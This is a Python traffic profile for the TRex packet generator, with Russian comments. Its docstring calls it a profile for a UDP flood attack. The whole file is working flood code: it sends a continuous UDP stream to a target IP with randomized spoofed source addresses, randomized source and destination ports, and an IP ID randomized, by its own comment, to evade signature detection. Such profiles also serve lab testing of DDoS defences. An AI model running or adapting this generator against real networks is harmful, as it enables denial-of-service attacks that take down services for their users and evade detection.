from trex_stl_lib.api import *

class STLU1(object):
    """
    Профиль для генерации UDP Flood атаки с рандомизацией портов и IP-адресов источника.
    """
    def __init__(self, tunables=None):
        self.tunables = tunables or {}
        
        self.c_start = self.tunables.get('client_start', '15.0.0.1')
        self.c_end   = self.tunables.get('client_end', '15.7.255.254')
        self.target_ip = self.tunables.get('server_start', '47.0.0.1')

        self.rampup = int(self.tunables.get('rampup_sec', 100))
        self.total_pps_base = 1000

    def get_streams(self, direction=0, **kwargs):
        if direction == 1:
            return []

        target_ip = self.target_ip
        src_ip_start = self.c_start
        src_ip_end = self.c_end

        dst_mac = kwargs.get("dst_mac")
        src_mac = kwargs.get("src_mac")
        eth = Ether(src=src_mac, dst=dst_mac) if dst_mac and src_mac else Ether()

        # Виртуальная машина (VM) TRex для динамической модификации пакетов на лету.
        vm = STLScVmRaw([
            # Рандомизация IP-адреса источника в заданном диапазоне.
            STLVmFlowVar(name="src_ip", min_value=src_ip_start, max_value=src_ip_end, size=4, op="random"),
            STLVmWrFlowVar(fv_name="src_ip", pkt_offset="IP.src"),
            
            # Рандомизация исходного UDP-порта.
            STLVmFlowVar(name="udp_sport", min_value=1025, max_value=65535, size=2, op="random"),
            STLVmWrFlowVar(fv_name="udp_sport", pkt_offset="UDP.sport"),
            
            # Рандомизация порта назначения UDP (ковровая бомбардировка портов цели).
            STLVmFlowVar(name="udp_dport", min_value=1, max_value=65535, size=2, op="random"),
            STLVmWrFlowVar(fv_name="udp_dport", pkt_offset="UDP.dport"),

            # Рандомизация IP ID для предотвращения детектирования по статичным сигнатурам.
            STLVmFlowVar(name="ip_id", min_value=1, max_value=65535, size=2, op="random"),
            STLVmWrFlowVar(fv_name="ip_id", pkt_offset="IP.id"),

            # Пересчет контрольной суммы IPv4 (UDP чексумма = 0, аппаратная оптимизация).
            STLVmFixIpv4(offset="IP") 
        ])

        base_pkt = eth / IP(src=src_ip_start, dst=target_ip) / UDP(dport=1025, sport=1025, chksum=0) / ('X' * 22)

        stream = STLStream(
            name="udp_random_ports",
            packet=STLPktBuilder(pkt=base_pkt, vm=vm),
            mode=STLTXCont(pps=self.total_pps_base) 
        )

        return [stream]

def register(tunables=None, **kwargs):
    return STLU1(tunables=tunables)